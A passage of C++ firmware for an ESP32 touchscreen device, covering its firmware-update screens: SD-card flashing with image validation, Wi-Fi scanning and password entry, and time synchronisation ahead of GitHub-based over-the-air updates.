    const char* s = (src[i] && src[i][0]) ? src[i] : "";
    strncpy(s_fwNavCache[i], s, sizeof(s_fwNavCache[i]) - 1);
    s_fwNavCache[i][sizeof(s_fwNavCache[i]) - 1] = '\0';
  }
  setTouchNavLabels(left, down, center, up, right);
  redrawTouchButtonBar();
}

void runUI();

static void fwEnsureToolbar() {
  if (!uiDrawn) {
    runUI();
  }
  if (featureHasTouchNavBar()) {
    maintainTouchNavBar();
  }
}

static void fwRestoreNavChrome() {
  if (!featureHasTouchNavBar()) {
    return;
  }
  invalidateTouchButtonCue();
  maintainTouchNavBar();
}

static void fwClearBody(uint16_t color = TFT_BLACK) {
  const int bottom = fwContentBottom();
  if (bottom > 37) {
    tft.fillRect(0, 37, 240, bottom - 37, color);
  }
  fwRestoreNavChrome();
}

static bool fwTouchInFooter(int x, int y, uint8_t index);
static bool fwTouchFooterLabel(int x, int y, const char* label);

static bool fwActionPressed(const char* label, int x = 0, int y = 0, bool touchValid = false) {
  if (!label || !label[0]) {
    return false;
  }
  if (featureHasTouchNavBar()) {
    if (strcmp(label, "Back") == 0 || strcmp(label, "Exit") == 0 || strcmp(label, "Cancel") == 0) {
      return isTouchNavButtonPressedEdge(BTN_LEFT);
    }
    if (strcmp(label, "Rescan") == 0) return isTouchNavButtonPressedEdge(BTN_DOWN);
    if (strcmp(label, "Start") == 0 || strcmp(label, "OK") == 0 || strcmp(label, "Open") == 0) {
      return isTouchNavButtonPressedEdge(BTN_SELECT);
    }
    if (strcmp(label, "Prev") == 0) {
      return isTouchNavButtonPressedEdge(BTN_UP);
    }
    if (strcmp(label, "Next") == 0) {
      return isTouchNavButtonPressedEdge(BTN_RIGHT);
    }
    return false;
  }
  return touchValid && fwTouchFooterLabel(x, y, label);
}

static void fwApplyTabNavLabels(const char* leftButton, const char* prevButton,
                                 const char* nextButton) {
  const char* left = nullptr;
  const char* center = nullptr;
  const char* up = nullptr;
  const char* right = nullptr;
  auto assign = [&](const char* btn) {
    if (!btn || !btn[0]) {
      return;
    }
    if (strcmp(btn, "Back") == 0 || strcmp(btn, "Exit") == 0 || strcmp(btn, "Cancel") == 0) {
      left = btn;
    } else if (strcmp(btn, "Start") == 0 || strcmp(btn, "OK") == 0 || strcmp(btn, "Rescan") == 0) {
      center = btn;
    } else if (strcmp(btn, "Prev") == 0) {
      up = btn;
    } else if (strcmp(btn, "Next") == 0) {
      right = btn;
    }
  };
  assign(leftButton);
  assign(prevButton);
  assign(nextButton);
  fwUpdateNavLabels(left, nullptr, center, up, right);
}

static void fwDrawFooterButtons() {
  for (uint8_t i = 0; i < s_fwFooterCount; ++i) {
    FeatureUI::drawButton(s_fwFooter[i]);
  }
}

static bool fwTouchInFooter(int x, int y, uint8_t index) {
  if (index >= s_fwFooterCount) return false;
  const auto& b = s_fwFooter[index];
  return x >= b.x && x <= (b.x + b.w) && y >= b.y && y <= (b.y + b.h);
}

static bool fwTouchFooterLabel(int x, int y, const char* label) {
  if (!label || !label[0]) return false;
  for (uint8_t i = 0; i < s_fwFooterCount; ++i) {
    if (s_fwFooter[i].label && strcmp(s_fwFooter[i].label, label) == 0) {
      return fwTouchInFooter(x, y, i);
    }
  }
  return false;
}

static void fwStoreFooter(const FeatureUI::Button* src, uint8_t count) {
  s_fwFooterCount = count;
  for (uint8_t i = 0; i < count && i < 4; ++i) {
    s_fwFooter[i] = src[i];
  }
}

void runUI() {
#define SCREEN_WIDTH  240
#define SCREENHEIGHT 320
#define STATUS_BAR_Y_OFFSET 20
#define STATUS_BAR_HEIGHT 16
#define ICON_SIZE 16
#define ICON_NUM 1

  static int iconX[ICON_NUM] = {10};
  static int iconY = STATUS_BAR_Y_OFFSET;

  static const unsigned char* icons[ICON_NUM] = {
    bitmap_icon_go_back
  };

  if (!uiDrawn) {
    tft.fillRect(0, STATUS_BAR_Y_OFFSET, SCREEN_WIDTH, STATUS_BAR_HEIGHT, DARK_GRAY);
    for (int i = 0; i < ICON_NUM; i++) {
      if (icons[i] != NULL) {
        tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_WHITE);
      }
    }
    tft.drawFastHLine(0, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, SCREEN_WIDTH, UI_LINE);
    uiDrawn = true;
  }

  static unsigned long lastAnimationTime = 0;
  static int animationState = 0;
  static int activeIcon = -1;
  static unsigned long lastSpamTime = 0;

  switch (animationState) {
    case 0:
      break;

    case 1:
      if (millis() - lastAnimationTime >= 150) {
        tft.drawBitmap(iconX[activeIcon], iconY, icons[activeIcon], ICON_SIZE, ICON_SIZE, TFT_WHITE);
        animationState = 2;
        lastAnimationTime = millis();
      }
      break;

    case 2:
      if (millis() - lastAnimationTime >= 200) {
        animationState = 3;
        lastAnimationTime = millis();
      }
      break;

    case 3:
      switch (activeIcon) {
         case 0:
           feature_exit_requested = true;
           animationState = 0;
           activeIcon = -1;
          break;
      }
      break;
  }

  static unsigned long lastTouchCheck = 0;
  const unsigned long touchCheckInterval = 50;

  if (millis() - lastTouchCheck >= touchCheckInterval) {
    int x, y;
    if (feature_active && readTouchXY(x, y)) { // Mark 1.21: top back icon always live
      if (y >= STATUS_BAR_Y_OFFSET && y <= STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT - 1) {
        for (int i = 0; i < ICON_NUM; i++) {
          if (x >= iconX[i] && x <= iconX[i] + ICON_SIZE - 1) {
            if (icons[i] != NULL && animationState == 0) {
              tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_BLACK);
              animationState = 1;
              activeIcon = i;
              lastAnimationTime = millis();
            }
            break;
          }
        }
      }
    }
    lastTouchCheck = millis();
  }
}

void drawButton(int x, int y, int w, int h, const char* label, bool highlight, bool disabled) {

  FeatureUI::ButtonStyle style = highlight ? FeatureUI::ButtonStyle::Primary
                                           : FeatureUI::ButtonStyle::Secondary;
  FeatureUI::drawButtonRect(x, y, w, h, label, style, false, disabled);
}

void drawTabBar(const char* leftButton, bool leftDisabled, const char* prevButton, bool prevDisabled, const char* nextButton, bool nextDisabled) {
  if (featureHasTouchNavBar()) {
    (void)leftDisabled;
    (void)prevDisabled;
    (void)nextDisabled;
    fwApplyTabNavLabels(leftButton, prevButton, nextButton);
    return;
  }
  FeatureUI::drawFooterBg();
  s_fwFooterCount = 0;

  const bool hasLeft = leftButton && leftButton[0];
  const bool hasMid = prevButton && prevButton[0];
  const bool hasRight = nextButton && nextButton[0];

  if (hasLeft && hasMid && hasRight) {
    FeatureUI::Button btns[3];
    FeatureUI::layoutFooter3(btns,
      leftButton, FeatureUI::ButtonStyle::Secondary,
      prevButton, FeatureUI::ButtonStyle::Secondary,
      nextButton, FeatureUI::ButtonStyle::Secondary,
      leftDisabled, prevDisabled, nextDisabled);
    fwStoreFooter(btns, 3);
  } else if (hasLeft && hasMid) {
    FeatureUI::Button btns[2];
    FeatureUI::layoutFooter2(btns,
      leftButton, FeatureUI::ButtonStyle::Secondary,
      prevButton, FeatureUI::ButtonStyle::Secondary,
      leftDisabled, prevDisabled);
    fwStoreFooter(btns, 2);
  } else if (hasLeft && hasRight) {
    FeatureUI::Button btns[2];
    FeatureUI::layoutFooter2(btns,
      leftButton, FeatureUI::ButtonStyle::Secondary,
      nextButton, FeatureUI::ButtonStyle::Secondary,
      leftDisabled, nextDisabled);
    fwStoreFooter(btns, 2);
  } else if (hasMid && hasRight) {
    FeatureUI::Button btns[2];
    FeatureUI::layoutFooter2(btns,
      prevButton, FeatureUI::ButtonStyle::Secondary,
      nextButton, FeatureUI::ButtonStyle::Secondary,
      prevDisabled, nextDisabled);
    fwStoreFooter(btns, 2);
  } else if (hasRight) {
    FeatureUI::layoutFooter1(s_fwFooter[0], nextButton, FeatureUI::ButtonStyle::Secondary, nextDisabled);
    s_fwFooterCount = 1;
  } else if (hasLeft) {
    FeatureUI::layoutFooter1(s_fwFooter[0], leftButton, FeatureUI::ButtonStyle::Secondary, leftDisabled);
    s_fwFooterCount = 1;
  } else if (hasMid) {
    FeatureUI::layoutFooter1(s_fwFooter[0], prevButton, FeatureUI::ButtonStyle::Secondary, prevDisabled);
    s_fwFooterCount = 1;
  }
  fwDrawFooterButtons();
}

static void drawNetworkTabBar(bool prevDisabled, bool nextDisabled) {
  if (featureHasTouchNavBar()) {
    fwUpdateNavLabels("Back", "Rescan", "Open", prevDisabled ? nullptr : "Prev",
                      nextDisabled ? nullptr : "Next");
    return;
  }
  FeatureUI::drawFooterBg();
  FeatureUI::Button btns[4];
  FeatureUI::layoutFooter4(btns,
    "Back", FeatureUI::ButtonStyle::Secondary,
    "Rescan", FeatureUI::ButtonStyle::Secondary,
    "Prev", FeatureUI::ButtonStyle::Secondary,
    "Next", FeatureUI::ButtonStyle::Secondary,
    false, false, prevDisabled, nextDisabled);
  fwStoreFooter(btns, 4);
  fwDrawFooterButtons();
}

void drawMenu() {
  tft.drawFastHLine(0, 19, 240, UI_LINE);
  const int bodyBottom = fwContentBottom();
  tft.fillRect(0, 37, 240, bodyBottom - 37, TFT_BLACK);

  tft.setTextSize(1);

  drawButton(BUTTON1_X, BUTTON1_Y, BUTTON_WIDTH, BUTTON_HEIGHT, "SD Update", false, false);
  drawButton(BUTTON2_X, BUTTON2_Y, BUTTON_WIDTH, BUTTON_HEIGHT, "GitHub OTA", false, false); // Mark 1.32 Web OTA removed
  tft.setTextSize(1); tft.setTextColor(UI_DIM_TEXT, FEATURE_BG);
  tft.setCursor(10, BUTTON2_Y + 32);
  tft.print("Repo: "); tft.println(GITHUB_OTA_REPO);
  tft.setCursor(10, BUTTON2_Y + 46);
  tft.print("Running: "); tft.println(MORTALDIV_VERSION);
  { char ss[33],pw[64]; tft.setCursor(10,BUTTON2_Y+60);
    if(settingsLoadWifi(ss,sizeof(ss),pw,sizeof(pw))){tft.print("Saved Wi-Fi: ");tft.println(ss);} else tft.println("Saved Wi-Fi: none"); }
  drawButton(BUTTON2_X, BUTTON2_Y+78, BUTTON_WIDTH, 28, "Change Wi-Fi", false, false);

  if (featureHasTouchNavBar()) {
    fwUpdateNavLabels("Exit", nullptr, nullptr, nullptr, nullptr);
  } else {
    FeatureUI::drawFooterBg();
    FeatureUI::layoutFooter1(s_fwFooter[0], "Back", FeatureUI::ButtonStyle::Secondary, false);
    s_fwFooterCount = 1;
    FeatureUI::drawButton(s_fwFooter[0]);
  }
}

bool checkButton(int16_t x, int16_t y, int buttonX, int buttonY, int buttonW, int buttonH) {
  return x >= buttonX && x <= buttonX + buttonW - 1 &&
         y >= buttonY && y <= buttonY + buttonH - 1;
}

// Returns true when Back was pressed via touch nav (edge already consumed).
static bool waitForTouchXY(int& x, int& y) {
  fwEnsureToolbar();
  while (true) {
    if (feature_exit_requested) {
      x = y = 0;
      return false;
    }
    if (featureHasTouchNavBar()) {
      maintainTouchNavBar();
      if (fwActionPressed("Back")) {
        x = y = 0;
        return true;
      }
    }
    if (readTouchXY(x, y)) {
      delay(80);
      return false;
    }
    delay(10);
  }
}

int yshift = 40;

void performSDUpdate() {
  updateStatusBar();
  runUI();
  uiDrawn = false;
  fwClearBody(TFT_BLACK);
  tft.setCursor(10, 10 + yshift);
  tft.setTextColor(TFT_WHITE, FEATURE_BG);
  tft.setTextSize(1);
  tft.println("SD Update");
  tft.setTextColor(TFT_GREEN, FEATURE_BG);
  tft.setCursor(10, 30 + yshift);
  tft.println("Insert SD card with");
  tft.setCursor(10, 40 + yshift);
  tft.println("firmware.bin in root");
  tft.setCursor(10, 50 + yshift);
  tft.println("Touch Start to update");

  drawTabBar("Start", false, "", false, "Back", false);
  fwRestoreNavChrome();

  bool waitingForStart = true;

  while (waitingForStart) {
    if (feature_exit_requested) {
      return;
    }
    if (featureHasTouchNavBar()) {
      maintainTouchNavBar();
    }
    if (fwActionPressed("Back")) {
      drawMenu();
      return;
    }
    if (fwActionPressed("Start")) {
      waitingForStart = false;
      continue;
    }
    int x, y;
    if (readTouchXY(x, y)) {
      if (fwActionPressed("Back", x, y, true)) {
        drawMenu();
        return;
      }
      if (fwActionPressed("Start", x, y, true)) {
        waitingForStart = false;
      }
      delay(50);
    } else {
      delay(10);
    }
  }

  fwClearBody(TFT_BLACK);
  tft.setCursor(10, 10 + yshift);
  tft.setTextColor(TFT_WHITE, FEATURE_BG);
  tft.setTextSize(1);
  tft.println("Starting SD Update...");
  drawTabBar("", false, "", false, "Back", false);
  fwRestoreNavChrome();
  fwEnsureToolbar();

  bool proceed = true;
  uint32_t lastInputMs = 0;
  while (proceed) {
    const uint32_t now = millis();
    if (feature_exit_requested) {
      return;
    }
    if ((uint32_t)(now - lastInputMs) >= 50u) {
      lastInputMs = now;
      if (featureHasTouchNavBar()) {
        maintainTouchNavBar();
      }
      if (fwActionPressed("Back")) {
        drawMenu();
        return;
      }
      int x, y;
      if (readTouchXY(x, y) && fwActionPressed("Back", x, y, true)) {
        drawMenu();
        return;
      }
    }

    tft.setTextColor(TFT_WHITE, FEATURE_BG);
    tft.setCursor(10, 30 + yshift);
    tft.println("Initializing SD...");

    bool ok = isSDCardAvailable();
    if (!ok) {
      tft.setTextColor(UI_WARN, FEATURE_BG);
      tft.setCursor(10, 40 + yshift);
      tft.println("X SD init failed!");
      tft.setCursor(10, 50 + yshift);
      tft.println("Touch to retry or Back");
      drawTabBar("", false, "", false, "Back", false);
      fwRestoreNavChrome();
      int x, y;
      if (waitForTouchXY(x, y)) {
        drawMenu();
        return;
      }
      tft.fillRect(0, 37, 240, fwContentBottom() - 37, TFT_BLACK);
      tft.setCursor(10, 10 + yshift);
      tft.setTextColor(TFT_WHITE, FEATURE_BG);
      tft.println("Starting SD Update...");
      drawTabBar("", false, "", false, "Back", false);
      fwRestoreNavChrome();
      continue;
    }
    tft.setTextColor(TFT_GREEN, FEATURE_BG);
    tft.setCursor(10, 40 + yshift);
    tft.println("SD card OK");

    if (!SD.exists(FIRMWARE_FILE)) {
      tft.setTextColor(UI_WARN, FEATURE_BG);
      tft.setCursor(10, 30 + yshift);
      tft.println("X Firmware not found!");
      tft.setCursor(10, 40 + yshift);
      tft.println("Touch to retry or Back");
      drawTabBar("", false, "", false, "Back", false);
      fwRestoreNavChrome();
      int x, y;
      if (waitForTouchXY(x, y)) {
        drawMenu();
        return;
      }
      tft.fillRect(0, 37, 240, fwContentBottom() - 37, TFT_BLACK);
      tft.setCursor(10, 10 + yshift);
      tft.setTextColor(TFT_WHITE, FEATURE_BG);
      tft.println("Starting SD Update...");
      drawTabBar("", false, "", false, "Back", false);
      fwRestoreNavChrome();
      continue;
    }

    File firmwareFile = SD.open(FIRMWARE_FILE, FILE_READ);
    if (!firmwareFile) {
      tft.setTextColor(UI_WARN, FEATURE_BG);
      tft.setCursor(10, 30 + yshift);
      tft.println("X File open failed!");
      tft.setCursor(10, 40 + yshift);
      tft.println("Touch to retry or Back");
      drawTabBar("", false, "", false, "Back", false);
      fwRestoreNavChrome();
      int x, y;
      if (waitForTouchXY(x, y)) {
        drawMenu();
        return;
      }
      tft.fillRect(0, 37, 240, fwContentBottom() - 37, TFT_BLACK);
      tft.setCursor(10, 10 + yshift);
      tft.setTextColor(TFT_WHITE, FEATURE_BG);
      tft.println("Starting SD Update...");
      drawTabBar("", false, "", false, "Back", false);
      fwRestoreNavChrome();
      continue;
    }

    size_t fileSize = firmwareFile.size();
    tft.setTextColor(TFT_WHITE, FEATURE_BG);
    tft.setCursor(10, 50 + yshift);
    tft.printf("Size: %u bytes\n", fileSize);
    // Mark 1.30: validate app image (magic 0xE9) + size before flashing;
    // a factory.bin or wrong file must not be written to the OTA slot.
    {
      uint8_t magic = 0;
      uint8_t desc[4] = {0};
      firmwareFile.seek(0);
      firmwareFile.read(&magic, 1);
      firmwareFile.seek(0x20);
      firmwareFile.read(desc, 4); // esp_app_desc magic 0xABCD5432
      firmwareFile.seek(0);
      const bool isApp = (magic == 0xE9 && desc[0] == 0x32 && desc[1] == 0x54 &&
                          desc[2] == 0xCD && desc[3] == 0xAB);
      // Mark 1.30 audit: factory.bin also starts 0xE9 (bootloader at
      // 0x2000, 0xFF at 0x20) so magic alone accepted it. App-desc
      // magic distinguishes a real app image.
      if (!isApp || fileSize < 100000 || fileSize > 0x600000) {
        tft.setTextColor(UI_WARN, FEATURE_BG);
        tft.setCursor(10, 60 + yshift);
        tft.println("X Not an app .bin image!");
        tft.setCursor(10, 70 + yshift);
        tft.println("Use .app.bin as firmware.bin");
        soundPlay(SoundFx::Error);
        firmwareFile.close();
        delay(2500);
        drawMenu();
        return;
      }
    }
    if (!Update.begin(fileSize)) {
      tft.setTextColor(UI_WARN, FEATURE_BG);
      tft.setCursor(10, 30 + yshift);
      tft.println("X Update init failed!");
      tft.setCursor(10, 40 + yshift);
      tft.println("Touch to retry or Back");
      drawTabBar("", false, "", false, "Back", false);
      fwRestoreNavChrome();
      int x, y;
      if (waitForTouchXY(x, y)) {
        drawMenu();
        return;
      }
      tft.fillRect(0, 37, 240, fwContentBottom() - 37, TFT_BLACK);
      tft.setCursor(10, 10 + yshift);
      tft.setTextColor(TFT_WHITE, FEATURE_BG);
      tft.println("Starting SD Update...");
      drawTabBar("", false, "", false, "Back", false);
      fwRestoreNavChrome();
      continue;
    }

    tft.setTextColor(TFT_WHITE, FEATURE_BG);
    tft.setCursor(10, 60 + yshift);
    tft.println("Updating...");
    size_t written = Update.writeStream(firmwareFile);
    firmwareFile.close(); // Mark 1.30 was never closed
    if (written != fileSize) {
      Update.abort(); // Mark 1.30 else next begin() fails 'already running'
      tft.setTextColor(UI_WARN, FEATURE_BG);
      tft.setCursor(10, 30 + yshift);
      tft.println("X Update failed!");
      tft.setCursor(10, 40 + yshift);
      tft.println("Touch to retry or Back");
      drawTabBar("", false, "", false, "Back", false);
      fwRestoreNavChrome();
      int x, y;
      if (waitForTouchXY(x, y)) {
        drawMenu();
        return;
      }
      tft.fillRect(0, 37, 240, fwContentBottom() - 37, TFT_BLACK);
      tft.setCursor(10, 10 + yshift);
      tft.setTextColor(TFT_WHITE, FEATURE_BG);
      tft.println("Starting SD Update...");
      drawTabBar("", false, "", false, "Back", false);
      fwRestoreNavChrome();
      continue;
    }

    tft.setTextColor(TFT_GREEN, FEATURE_BG);
    tft.setCursor(10, 20 + yshift);
    tft.println("Update OK!");
    if (Update.end(true)) {
      tft.setTextColor(TFT_WHITE, FEATURE_BG);
      tft.setCursor(10, 30 + yshift);
      tft.println("Rebooting...");
      delay(2000);
      ESP.restart();
    } else {
      Update.abort(); // Mark 1.30
      tft.setTextColor(UI_WARN, FEATURE_BG);
      tft.setCursor(10, 30 + yshift);
      tft.println("X Finalize failed!");
      tft.setCursor(10, 40 + yshift);
      tft.println("Touch to retry or Back");
      drawTabBar("", false, "", false, "Back", false);
      fwRestoreNavChrome();
      int x, y;
      if (waitForTouchXY(x, y)) {
        drawMenu();
        return;
      }
      tft.fillRect(0, 37, 240, fwContentBottom() - 37, TFT_BLACK);
      tft.setCursor(10, 10 + yshift);
      tft.setTextColor(TFT_WHITE, FEATURE_BG);
      tft.println("Starting SD Update...");
      drawTabBar("", false, "", false, "Back", false);
      fwRestoreNavChrome();
      continue;
    }
    proceed = false;
  }
}

static bool selectWiFiNetworkOnce(bool& rescan) {
  rescan = false;
  uiDrawn = false;
  tft.fillRect(0, 37, 240, 320, TFT_BLACK);
  tft.drawFastHLine(0, 19, 240, UI_LINE);
  tft.setCursor(10, 50);
  tft.setTextColor(GREEN);
  tft.setTextSize(1);
  tft.println("Scanning.");
  // Mark 1.33 async scan (audit 16): Exit/Back alive while scanning,
  // checked STA mode inside wifiAsyncScanBegin (audit 12). Was a
  // sync WiFi.scanNetworks() freeze with unchecked WiFi.mode().
  int numNetworks = -1;
  if (wifiAsyncScanBegin("FirmwareUpdate")) {
    while ((numNetworks = wifiAsyncScanPoll("FirmwareUpdate")) == -2) {
      if (featureHasTouchNavBar()) {
        maintainTouchNavBar();
      }
      if (feature_exit_requested || fwActionPressed("Back")) {
        wifiAsyncScanAbort("FirmwareUpdate");
        soundPlay(SoundFx::Back);
        return false;
      }
      delay(20);
    }
  }
  if (numNetworks <= 0) {
    tft.fillRect(0, 37, 240, 320, TFT_BLACK);
    tft.drawFastHLine(0, 19, 240, UI_LINE);
    tft.setTextColor(GREEN);
    tft.setCursor(10, 50);
    tft.println("No networks found.");
    tft.setCursor(10, 60);
    tft.println("Touch to retry");
    drawTabBar("Back", false, "Rescan", false, "", true);
    fwEnsureToolbar();
    if (numNetworks < 0) wifiShowRadioError("Firmware Update", "STA scan failed"); // reaudit 25 last
    while (true) {
      if (featureHasTouchNavBar()) {
        maintainTouchNavBar();
      }
      if (fwActionPressed("Back")) {
        return false;
      }
      if (fwActionPressed("Rescan")) {
        { rescan = true; return false; } // Mark 1.31 was recursion
      }
      int x, y;
      if (readTouchXY(x, y)) {
        delay(200);
        if (fwActionPressed("Back", x, y, true)) {
          return false;
        }
        if (fwActionPressed("Rescan", x, y, true)) {
          { rescan = true; return false; } // Mark 1.31 was recursion
        }
        break;
      }
      delay(10);
    }
    return false;
  }

  static NetworkInfo s_networksBuf[50]; // reaudit 26: no new[] OOM path
  NetworkInfo* networks = s_networksBuf;
  int storedNetworks = 0;
  for (int i = 0; i < numNetworks && storedNetworks < 50; i++) {
    if (WiFi.SSID(i).length() == 0) {
      continue; // hidden SSID: async scan shows them, old sync did not
    }
    strncpy(networks[storedNetworks].ssid, WiFi.SSID(i).c_str(), 31);
    networks[storedNetworks].ssid[31] = '\0';
    networks[storedNetworks].rssi = WiFi.RSSI(i);
    networks[storedNetworks].channel = WiFi.channel(i);
    networks[storedNetworks].authmode = WiFi.encryptionType(i);
    storedNetworks++;
  }
  WiFi.scanDelete();
  numNetworks = storedNetworks;
  if (numNetworks <= 0) {
      return false; // caller redraws menu; Rescan via GitHub OTA again
  }
  soundPlay(SoundFx::ScanDone);

  int startIndex = 0;
  int selectedIndex = 0;
  bool selected = false;
  int lastPaintedStart = -1;
  int lastPaintedSel = -2;
  while (!selected) {
    if (featureHasTouchNavBar()) {
      maintainTouchNavBar();
    }
    if (feature_exit_requested) {
      wifiPassword[0] = '\0';
      return false;
    }
    if (fwActionPressed("Back")) {
      wifiPassword[0] = '\0';
      return false;
    }
    if (fwActionPressed("Rescan")) {
      { rescan = true; return false; } // Mark 1.31 was recursion
    }
    if (fwActionPressed("Prev") && startIndex > 0) {
      startIndex -= FW_NETWORKS_PER_PAGE;
      selectedIndex = startIndex;
    }
    if (fwActionPressed("Next") && startIndex + FW_NETWORKS_PER_PAGE < numNetworks) {
      startIndex += FW_NETWORKS_PER_PAGE;
      selectedIndex = -1;
    }
    if (startIndex != lastPaintedStart || selectedIndex != lastPaintedSel) {
      drawNetworkList(startIndex, numNetworks, networks, selectedIndex);
      lastPaintedStart = startIndex;
      lastPaintedSel = selectedIndex;
    }
    if (fwActionPressed("Open") && selectedIndex>=0 && selectedIndex<numNetworks) {
      strncpy(selectedSSID,networks[selectedIndex].ssid,32);selectedSSID[32]=0;
      s_selectedAuth=networks[selectedIndex].authmode; selected=true; break;
    }
    int x, y;
    if (!readTouchXY(x, y)) {
      delay(10);
      continue;
    }
    delay(120);
    int y_pos = NETWORK_Y_START;
    int end_index = min(startIndex + FW_NETWORKS_PER_PAGE, numNetworks);
    for (int i = startIndex; i < end_index && y_pos < 300; i++) {
      if (x >= 5 && x < SCREEN_WIDTH - 5 && y >= y_pos && y < y_pos + NETWORK_ROW_HEIGHT) {
        if (selectedIndex == i) {
          strncpy(selectedSSID, networks[i].ssid, 32); selectedSSID[32]='\0';
          s_selectedAuth = networks[i].authmode; selected = true;
        } else { selectedIndex = i; soundPlay(SoundFx::Move); }
        break;
      }
      y_pos += NETWORK_ROW_HEIGHT;
    }

    if (fwActionPressed("Back", x, y, true)) {
      wifiPassword[0] = '\0';
      return false;
    }
    if (fwActionPressed("Rescan", x, y, true)) {
      { rescan = true; return false; } // Mark 1.31 was recursion
    }
    if (fwActionPressed("Prev", x, y, true) && startIndex > 0) {
      startIndex -= FW_NETWORKS_PER_PAGE;
      selectedIndex = startIndex;
    }
    if (fwActionPressed("Next", x, y, true) && startIndex + FW_NETWORKS_PER_PAGE < numNetworks) {
      startIndex += FW_NETWORKS_PER_PAGE;
      selectedIndex = -1;
    }
  }

  return true;
}

bool selectWiFiNetwork() { // Mark 1.31 loop, not recursion (stack)
  for (;;) {
    bool rescan = false;
    const bool ok = selectWiFiNetworkOnce(rescan);
    if (!rescan) return ok;
  }
}

void drawNetworkList(int startIndex, int numNetworks, NetworkInfo* networks, int selectedIndex) {
  tft.drawFastHLine(0, 19, 240, UI_LINE);
  const int bodyBottom = fwContentBottom();
  tft.fillRect(0, 37, 240, bodyBottom - 37, TFT_BLACK);
  tft.setTextSize(1); tft.setTextColor(GREEN,FEATURE_BG); tft.setCursor(10,42);
  tft.printf("Select Wi-Fi  %d/%d", startIndex/FW_NETWORKS_PER_PAGE+1,
             max(1,(numNetworks+FW_NETWORKS_PER_PAGE-1)/FW_NETWORKS_PER_PAGE));
  tft.setCursor(10,54); tft.setTextColor(UI_DIM_TEXT,FEATURE_BG);
  tft.print("Tap select, tap again/Open");
  int end_index=min(startIndex+FW_NETWORKS_PER_PAGE,numNetworks);
  for(int i=startIndex;i<end_index;i++){
    int y=NETWORK_Y_START+(i-startIndex)*NETWORK_ROW_HEIGHT;
    bool sel=(i==selectedIndex);
    tft.fillRoundRect(5,y,230,34,6,sel?GREEN:FEATURE_BG);
    tft.drawRoundRect(5,y,230,34,6,GREEN);
    char ssid[24]; strncpy(ssid,networks[i].ssid,20);ssid[20]=0;
    if(strlen(networks[i].ssid)>20)strcat(ssid,"...");
    tft.setTextSize(2); tft.setTextColor(sel?TFT_BLACK:TFT_WHITE,sel?GREEN:FEATURE_BG);
    tft.setCursor(12,y+3); tft.print(ssid);
    tft.setTextSize(1); tft.setCursor(12,y+22);
    tft.printf("%s  %ddBm  Ch%d  %s",networks[i].channel>=32?"5G":"2.4G",networks[i].rssi,networks[i].channel,networks[i].authmode==WIFI_AUTH_OPEN?"OPEN":"WPA");
  }
  drawNetworkTabBar(startIndex==0,(startIndex+FW_NETWORKS_PER_PAGE)>=numNetworks);
  fwEnsureToolbar();
}

bool enterWiFiPassword() {
  wifiPassword[0] = '\0';

  static char title1[48]; snprintf(title1,sizeof(title1),"Wi-Fi: %.32s",selectedSSID);
  OnScreenKeyboardConfig cfg;
  cfg.titleLine1      = title1;
  cfg.titleLine2      = "Enter password. SHOW/HIDE top-right";
  cfg.maskInput       = true;
  osKeyboardUseStandardLayout(cfg);
  cfg.maxLen          = PASSWORD_MAX_LENGTH;
  cfg.shuffleNames    = nullptr;
  cfg.shuffleCount    = 0;
  cfg.buttonsY        = 195;
  cfg.backLabel       = "Back";
  cfg.middleLabel     = "Del";
  cfg.okLabel         = "OK";
  cfg.enableShuffle   = false;
  cfg.requireNonEmpty = true;
  cfg.emptyErrorMsg   = "Password cannot be empty!";

  OnScreenKeyboardResult r = showOnScreenKeyboard(cfg, "");

  if (!r.accepted) {

    wifiPassword[0] = '\0';
    return false;
  }

  size_t n = min((size_t)PASSWORD_MAX_LENGTH, (size_t)r.text.length());
  for (size_t i = 0; i < n; ++i) {
    wifiPassword[i] = r.text[i];
  }
  wifiPassword[n] = '\0';

  return true;
}

/* Mark 1.30: GitHub Releases OTA. Repo/asset configured in
 * ota_config.h (single place). Checks latest release over HTTPS
 * (CA bundle verified), compares Mark number, downloads the
 * .app.bin asset into the inactive OTA partition with progress.
 * Mark 1.33 (audit 10): dead Web OTA #if-0 code + login/server
 * HTML deleted; SD + GitHub OTA are the only update paths.
 * Mark 1.30: TLS cert verification needs sane wall-clock time.
 * Without NTP the CA-bundle check fails on cert expiry. */
static bool fwTimeSane(){return time(nullptr)>=1735689600;}
static bool fwHttpDateFallback(){
  WiFiClient c; c.setTimeout(5000); if(!c.connect("github.com",80)&&!c.connect("api.github.com",80))return false;
  c.print("HEAD / HTTP/1.0\r\nHost: github.com\r\nUser-Agent: Mortal-DIV\r\n\r\n");
  uint32_t t0=millis(); String line;
  while(c.connected()&&millis()-t0<5000){ if(!c.available()){delay(10);continue;} line=c.readStringUntil('\n');
    if(line.startsWith("Date:")){ struct tm tmv={}; const char* d=line.c_str()+5; while(*d==' ')d++;
      if(strptime(d,"%a, %d %b %Y %H:%M:%S",&tmv)){time_t e=mktime(&tmv); /* TZ UTC default */
        struct timeval tv={e,0}; settimeofday(&tv,nullptr); c.stop(); return fwTimeSane(); } }
    if(line=="\r"||line=="")break; }
  c.stop(); return false;
}
static void fwBuildDateFallback(){
  // Last resort: build date noon UTC keeps TLS date plausible; CA
  // verification still runs, digest still fail-closed.
  static const char* mon="JanFebMarAprMayJunJulAugSepOctNovDec";
  char m[4]={0}; int day=1,year=2026; sscanf(__DATE__,"%3s %d %d",m,&day,&year);
  const char* q=strstr(mon,m); int month=q?(q-mon)/3:0;
  struct tm tmv={}; tmv.tm_year=year-1900;tmv.tm_mon=month;tmv.tm_mday=day;tmv.tm_hour=12;
  struct timeval tv={mktime(&tmv),0}; settimeofday(&tv,nullptr);
}
static bool fwSyncTimeNtp() {
  if(fwTimeSane())return true;
  configTime(0,0,"pool.ntp.org","time.google.com","time.cloudflare.com");
  const uint32_t t0=millis();
  while(!fwTimeSane()&&millis()-t0<12000){
    maintainTouchNavBar(); if(feature_exit_requested||fwActionPressed("Back"))return false; delay(100);
  }
  if(fwTimeSane())return true;
  if(fwHttpDateFallback())return true;
  fwBuildDateFallback();
  return fwTimeSane(); // proceed; TLS+digest still verify
}
static bool fwTryConnect(const char* ssid,const char* pass,bool openAp){
  tft.fillRect(0,37,240,fwContentBottom()-37,TFT_BLACK);
